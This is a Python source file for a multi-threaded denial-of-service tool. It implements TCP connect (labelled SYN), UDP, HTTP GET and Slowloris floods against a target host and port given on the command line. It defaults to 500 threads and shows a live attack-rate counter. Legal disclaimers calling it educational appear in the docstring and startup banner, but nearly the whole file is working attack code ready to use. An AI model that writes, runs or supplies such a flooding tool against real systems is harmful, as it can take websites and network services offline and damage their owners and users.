import threading
import socket
import random
import time
import argparse
from urllib.parse import urlparse
import concurrent.futures
import ipaddress
import logging

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(levelname)s: %(message)s')

class DDoSAttack:
    """
    A conceptual example of a Distributed Denial-of-Service (DDoS) Tool.
    This tool demonstrates basic functionalities for launching various types of DDoS attacks.

    WARNING: This tool is for educational and ethical hacking purposes ONLY.
    Launching a DDoS attack on any network or system without explicit permission
    is illegal and can lead to severe legal consequences. Do not deploy or use
    this code on any system without explicit permission. The developer is not
    responsible for any misuse or damage caused by this software.
    """

    def __init__(self, target, target_port, num_threads=500):
        self.target = target
        self.target_ip = None
        self.target_port = target_port
        self.num_threads = num_threads
        self.attack_num = 0
        self.running = True
        self.lock = threading.Lock()
        self.start_time = time.time()
        self._validate_target()

    def _validate_target(self):
        try:
            self.target_ip = str(ipaddress.ip_address(self.target))
        except ValueError:
            try:
                self.target_ip = socket.gethostbyname(self.target)
            except socket.gaierror:
                raise ValueError(f"Invalid target: Could not resolve hostname or IP address for {self.target}")
        if not (1 <= self.target_port <= 65535):
            raise ValueError(f"Invalid port: {self.target_port}. Port must be between 1 and 65535.")

    def _syn_flood(self):
        while self.running:
            try:
                s_tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s_tcp.settimeout(1)
                s_tcp.connect((self.target_ip, self.target_port))
                s_tcp.close()
                with self.lock:
                    self.attack_num += 1
            except Exception as e:
                logging.debug(f"SYN Flood error: {e}")

    def _udp_flood(self):
        while self.running:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                data = random._urandom(1024)
                s.sendto(data, (self.target_ip, self.target_port))
                s.close()
                with self.lock:
                    self.attack_num += 1
            except Exception as e:
                logging.debug(f"UDP Flood error: {e}")

    def _http_flood(self):
        while self.running:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.connect((self.target_ip, self.target_port))
                user_agents = [
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36",
                    "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:54.0) Gecko/20100101 Firefox/54.0",
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_5) AppleWebKit/603.2.4 (KHTML, like Gecko) Version/10.1.1 Safari/603.2.4"
                ]
                # More sophisticated HTTP flood with random paths and headers
                path = '/' + ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=random.randint(5, 15)))
                get_request = f"GET {path} HTTP/1.1\r\nHost: {self.target_ip}\r\nUser-Agent: {random.choice(user_agents)}\r\nConnection: keep-alive\r\nCache-Control: no-cache\r\nAccept-Language: en-US,en;q=0.9\r\n\r\n"
                s.send(get_request.encode('ascii'))
                s.close()
                with self.lock:
                    self.attack_num += 1
            except Exception as e:
                logging.debug(f"HTTP Flood error: {e}")

    def _slowloris_attack(self):
        list_of_sockets = []
        headers = [
            "User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:54.0) Gecko/20100101 Firefox/54.0",
            "Accept-language: en-US,en,q=0.5"
        ]
        
        def _send_header(sock, header):
            sock.send(f"{header}\r\n".encode("utf-8"))

        while self.running:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((self.target_ip, self.target_port))
                s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode("utf-8"))
                for header in headers:
                    _send_header(s, header)
                list_of_sockets.append(s)
                with self.lock:
                    self.attack_num += 1
                
                for sock in list(list_of_sockets):
                    try:
                        sock.send(f"X-a: {random.randint(1, 5000)}\r\n".encode("utf-8"))
                    except socket.error:
                        list_of_sockets.remove(sock)
                time.sleep(15) # Send partial headers every 15 seconds
            except Exception as e:
                logging.debug(f"Slowloris error: {e}")

    def start_attack(self, attack_type=None):
        if attack_type is None:
            attack_type = random.choice(["syn", "udp", "http", "slowloris"])

        logging.info(f"Starting {attack_type.upper()} Flood attack on {self.target_ip}:{self.target_port} with {self.num_threads} threads...")
        
        attack_functions = {
            "syn": self._syn_flood,
            "udp": self._udp_flood,
            "http": self._http_flood,
            "slowloris": self._slowloris_attack
        }

        if attack_type not in attack_functions:
            logging.error("Invalid attack type specified. Supported types: syn, udp, http, slowloris")
            return

        target_func = attack_functions[attack_type]

        with concurrent.futures.ThreadPoolExecutor(max_workers=self.num_threads) as executor:
            futures = [executor.submit(target_func) for _ in range(self.num_threads)]
            
            try:
                while self.running:
                    elapsed_time = time.time() - self.start_time
                    if elapsed_time > 0:
                        attack_rate = self.attack_num / elapsed_time
                        print(f"[*] Attacks: {self.attack_num} | Rate: {attack_rate:.2f} attacks/sec", end='\r')
                    time.sleep(1)
            except KeyboardInterrupt:
                logging.info("\nStopping attack...")
                self.running = False
                executor.shutdown(wait=False) # Don't wait for threads to finish
                logging.info("Attack stopped.")

if __name__ == "__main__":
    # Legal Warning
    print("--------------------------------------------------------------------")
    print("WARNING: This tool is for educational and ethical hacking purposes ONLY.")
    print("Launching a DDoS attack on any network or system without explicit permission")
    print("is illegal and can lead to severe legal consequences. Do not deploy or use")
    print("this code on any system without explicit permission. The developer is not")
    print("responsible for any misuse or damage caused by this software.")
    print("--------------------------------------------------------------------\n")

    parser = argparse.ArgumentParser(description="Distributed Denial-of-Service (DDoS) Tool.")
    parser.add_argument("--target", required=True, help="Target IP address or hostname.")
    parser.add_argument("--target_port", type=int, required=True, help="Target port number.")
    parser.add_argument("--threads", type=int, default=500, help="Number of attack threads.")
    parser.add_argument("--attack_type", default=None, choices=["syn", "udp", "http", "slowloris"], help="Type of DDoS attack to perform (syn, udp, http, slowloris). If not specified, a random type will be chosen.")

    args = parser.parse_args()

    try:
        ddos_tool = DDoSAttack(args.target, args.target_port, args.threads)
        ddos_tool.start_attack(args.attack_type)
    except ValueError as e:
        logging.error(f"Error: {e}")
    except Exception as e:
        logging.error(f"An unexpected error occurred: {e}")